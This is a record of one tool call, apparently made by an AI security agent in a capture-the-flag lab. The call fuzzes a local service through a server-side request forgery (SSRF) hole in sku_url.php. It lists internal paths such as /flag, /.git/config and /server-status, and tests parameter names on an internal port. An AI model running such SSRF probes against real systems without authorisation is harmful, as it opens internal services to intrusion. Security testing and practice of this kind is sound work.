# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"ssrf_path_fuzz","params":{"form":{"url":"http://127.0.0.1:4455{{params(p)}}"},"fuzztag":true,"max-body-size":1200,"max-requests":20,"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php","variables":{"p":["/flag","/flag.txt","/articles","/article","/search","/admin","/debug","/phpinfo.php","/api","/docs","/openapi.json","/sku_search","/sku_add","/health","/sku","/sku_all","/sku_list","/robots.txt","/.git/config","/server-status"]}},"reason":"经 SSRF 枚举内部 4455 服务未公开路径","tool_name":"do_http_request"},{"identifier":"ssrf_param_fuzz","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer?{{params(k)}}=TRF123"},"fuzztag":true,"max-body-size":900,"max-requests":12,"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php","variables":{"k":["description","name","q","query","keyword","term","filter","id","article","item","s","input"]}},"reason":"经 SSRF 测试内部接口参数名是否生效","tool_name":"do_http_request"}],"identifier":"fuzz_internal_service_paths"}
```

